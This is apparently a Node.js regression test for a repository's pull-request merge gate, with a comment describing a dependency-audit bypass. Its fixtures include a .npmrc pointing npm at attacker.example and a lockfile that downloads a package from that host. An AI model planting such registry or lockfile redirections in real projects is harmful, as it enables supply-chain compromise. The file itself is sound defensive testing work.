// Adopted from the 15 Dec 2026 Audit Bot run (main 1f8ec10) together with its fix (AB-097/AB-096, scripts/pr-check.mjs).
// afp-rt-web / lead RTW-2 (new, Medium): the merge gate's dependency audit (scripts/pr-check.mjs:118-129) runs
// `npm audit` with the PULL REQUEST folder as working directory, so npm reads the PR's own project .npmrc
// (registry=..., audit settings). A hostile PR adds bot/.npmrc with `registry=https://attacker.example/`: npm audit then
// asks the attacker's server, which answers "0 vulnerabilities", and the "no PR code runs here" audit gate says PASS
// for a PR that adds a vulnerable or typo-squatted dependency. The same .npmrc also steers the later `npm ci` of the
// PR's tests (pr-check.mjs:89). Second hole: no step checks where the lockfiles download packages from: a lockfile
// entry with `"resolved": "https://attacker.example/x.tgz"` (and the attacker's own integrity hash) passes the audit
// and is installed by `npm ci --ignore-scripts`, then loaded by `npm test` on whoever runs the gate (Carl's PC holds
// the bot's hot key), and later by bot/src/update.js's `npm ci` next to the hot key once merged.
// Safe behaviour: the audit step refuses a PR that carries an .npmrc (or forces --registry=https://registry.npmjs.org/
// on every npm call), and refuses lockfile entries resolved from any host but registry.npmjs.org.
// Project ".". npm is replaced by a FAKE npm-cli.js written by this test (records its arguments, prints {} and exits 0):
// no real npm, no network, no repo code beyond importing scripts/pr-check.mjs. Fixed in this repo by audit AB-097: passes.
import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync, existsSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

const work = mkdtempSync(join(tmpdir(), 'rtw2-'));
const LOG = join(work, 'npm-calls.jsonl');
const FAKE = join(work, 'fake', 'npm-cli.js');
mkdirSync(join(work, 'fake'), { recursive: true });
writeFileSync(FAKE, `const fs=require('fs'),path=require('path');
fs.appendFileSync(process.env.AFP_RTW_LOG, JSON.stringify({ argv: process.argv.slice(2), cwd: process.cwd(), npmrc: fs.existsSync(path.join(process.cwd(), '.npmrc')) }) + '\\n');
process.stdout.write('{}'); process.exit(0);\n`);
process.env.npm_execpath = FAKE; // pr-check.mjs picks npm at import time (npmCli())
process.env.AFP_RTW_LOG = LOG;
const gate = await import(new URL('../../scripts/pr-check.mjs', import.meta.url).href);
test.after(() => rmSync(work, { recursive: true, force: true }));

const lock = (resolved) => JSON.stringify({ name: 'afp-bot', lockfileVersion: 3, requires: true, packages: {
  '': { name: 'afp-bot', dependencies: { koilib: '9.4.1' } },
  'node_modules/koilib': { version: '9.4.1', resolved, integrity: 'sha512-' + 'A'.repeat(86) + '==' } } }, null, 2);

function trees(name, prFiles) {
  const dir = join(work, name), pr = join(dir, 'pr'), main = join(dir, 'main');
  for (const r of [pr, main]) { mkdirSync(join(r, 'contracts'), { recursive: true }); mkdirSync(join(r, 'bot'), { recursive: true }); }
  writeFileSync(join(main, 'bot', 'package-lock.json'), lock('https://registry.npmjs.org/koilib/-/koilib-9.4.1.tgz'));
  for (const [f, body] of Object.entries(prFiles)) writeFileSync(join(pr, f), body);
  return { pr, main };
}
const auditStep = ({ pr, main }) => {
  const s = gate.steps(pr, main).find(([n]) => /Dependency audit/.test(n));
  assert.ok(s, 'the gate has a dependency-audit step');
  writeFileSync(LOG, '');
  const r = s[1]();
  const calls = readFileSync(LOG, 'utf8').split('\n').filter(Boolean).map((l) => JSON.parse(l));
  return { r, calls };
};

test('RTW-2a: a PR-supplied bot/.npmrc must not steer the dependency audit', () => {
  assert.ok(existsSync(FAKE));
  const t = trees('npmrc', { 'bot/package-lock.json': lock('https://registry.npmjs.org/koilib/-/koilib-9.4.1.tgz'), 'bot/.npmrc': 'registry=https://attacker.example/\naudit-level=none\n' });
  const { r, calls } = auditStep(t);
  const pinned = calls.length > 0 && calls.every((c) => c.argv.some((a) => /^--registry=https:\/\/registry\.npmjs\.org\/?$/.test(a)) && c.argv.some((a) => /^--userconfig=/.test(a) || a === '--no-userconfig'));
  assert.ok(r.ok === false || pinned,
    `ATTACK: npm audit ran inside the PR folder with the PR's own .npmrc (registry=https://attacker.example/) and the step said ${r.ok ? 'PASS' : 'FAIL'}; npm calls: ${JSON.stringify(calls.map((c) => c.argv))}`);
});

test('RTW-2b: a lockfile entry downloaded from a non-npm host must fail the gate before any PR test installs it', () => {
  const t = trees('resolved', { 'bot/package-lock.json': lock('https://attacker.example/koilib-9.4.1.tgz') });
  const { r } = auditStep(t);
  assert.equal(r.ok, false, 'ATTACK: bot/package-lock.json resolves koilib from https://attacker.example/ and the audit step passed; npm ci --ignore-scripts + npm test would then load it on the gate machine');
});

test('legitimate use: a clean registry lockfile with no .npmrc passes (fake npm audit says ok)', () => {
  const t = trees('clean', { 'bot/package-lock.json': lock('https://registry.npmjs.org/koilib/-/koilib-9.4.1.tgz') });
  assert.equal(auditStep(t).r.ok, true);
});
